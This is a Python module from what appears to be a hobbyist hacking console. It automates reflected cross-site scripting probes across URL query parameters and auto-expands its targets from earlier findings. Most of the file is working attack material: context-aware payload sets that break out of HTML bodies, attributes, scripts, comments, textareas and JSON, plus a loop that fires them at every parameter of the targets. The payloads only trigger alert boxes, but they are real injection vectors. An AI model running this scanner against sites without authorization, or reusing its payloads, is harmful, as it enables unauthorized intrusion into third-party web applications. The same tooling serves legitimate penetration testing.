# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_xss.py — REPLACE. Auto-expands targets from findings.
import urllib.parse
import re
import json
import random
import string
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client
from core.analyze import detect_context, classify_response

MODULE_INFO = {
    "name": "web_xss",
    "category": "web",
    "description": "XSS probe — multi-context, DOM sinks, auto-expands from findings",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "DELAY": "0.4",
    "EXPAND": "yes",
}
REQUIRED = ["TARGET"]


def _token():
    return "mx" + "".join(random.choices(string.ascii_lowercase, k=6))


def _payloads(ctx, marker):
    M = marker
    sets = {
        "body": [f"<script>alert('{M}')</script>", f"<img src=x onerror=alert('{M}')>",
                 f"<svg onload=alert('{M}')>"],
        "attribute_double": [f'"><script>alert("{M}")</script>', f'"><img src=x onerror=alert("{M}")>'],
        "attribute_single": [f"'><script>alert('{M}')</script>", f"'><img src=x onerror=alert('{M}')>"],
        "attribute_unquoted": [f" onmouseover=alert('{M}') ", f" autofocus onfocus=alert('{M}') "],
        "script": [f"';alert('{M}')//", f'";alert("{M}")//', f"</script><script>alert('{M}')</script>"],
        "comment": [f"--><script>alert('{M}')</script>"],
        "href": [f"javascript:alert('{M}')"],
        "textarea": [f"</textarea><script>alert('{M}')</script>"],
        "title": [f"</title><script>alert('{M}')</script>"],
        "json": [f'"}}<script>alert(\'{M}\')</script>'],
    }
    return sets.get(ctx, [f"<script>alert('{M}')</script>"])


def _is_xss(body, marker):
    if not body or not marker:
        return False
    return any(s in body for s in [
        f"<script>alert('{marker}')</script>", f'<script>alert("{marker}")</script>',
        f"<img src=x onerror=alert('{marker}')>", f"<svg onload=alert('{marker}')>",
        f"javascript:alert('{marker}')", f"onmouseover=alert('{marker}')",
        f"onfocus=alert('{marker}')", f"onclick=alert('{marker}')",
    ])


def _test_url(client, url, delay, findings):
    hits = 0
    parsed = urllib.parse.urlparse(url)
    if not parsed.query:
        return 0
    params = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    base_url = urllib.parse.urlunparse(parsed._replace(query=""))

    for field in params:
        marker = _token()
        q = {k: (v[0] if v else "") for k, v in params.items()}
        q[field] = marker
        r = client.get(base_url + "?" + urllib.parse.urlencode(q))
        if not r.ok:
            continue
        ctx = detect_context(r.body, marker)
        info(f"  param '{field}'  ctx={ctx['context']}  found={ctx['found']}")
        payloads = _payloads(ctx["context"], _token()) if ctx["found"] else _payloads("none", _token())
        for p in payloads:
            m = re.search(r"alert\(['\"]?([a-zA-Z0-9]+)", p)
            fresh = m.group(1) if m else _token()
            q[field] = p
            r2 = client.get(base_url + "?" + urllib.parse.urlencode(q))
            if r2.ok and _is_xss(r2.body, fresh):
                found(f"XSS: param '{field}' ctx={ctx['context']} @ {url}")
                if findings:
                    findings.add_vuln({
                        "type": "xss_reflected",
                        "url": url,
                        "param": field,
                        "detail": f"ctx={ctx['context']} payload={p[:120]}",
                    }, severity="HIGH")
                hits += 1
                break
    return hits


def run(options, findings=None):
    given = options["TARGET"].strip()
    delay = float(options.get("DELAY", "0.4"))
    expand = options.get("EXPAND", "yes").lower() == "yes"

    client = get_client(findings.workspace if findings else "default")
    module("REFLECTED XSS PROBE")
    info(f"Input target: {given}")

    if expand and findings:
        targets = findings.expand_targets(given, mode="urls")
        targets_with_params = [u for u in targets if "?" in u]
        info(f"findings expansion: {len(targets_with_params)} param-bearing URL(s)")
        if targets_with_params:
            for u in targets_with_params[:5]:
                info(f"  → {u}")
            if len(targets_with_params) > 5:
                info(f"  ... +{len(targets_with_params) - 5} more")
            targets = targets_with_params
        else:
            targets = [given]
    else:
        targets = [given]

    divider()
    total = 0
    for i, url in enumerate(targets, 1):
        info(f"[{i}/{len(targets)}] {url}")
        try:
            total += _test_url(client, url, delay, findings)
        except KeyboardInterrupt:
            break
        except Exception as e:
            warn(f"  error: {e}")

    divider()
    if total:
        success(f"XSS probe complete — {total} finding(s)")
    else:
        info(f"XSS probe complete — no XSS in {len(targets)} target(s)")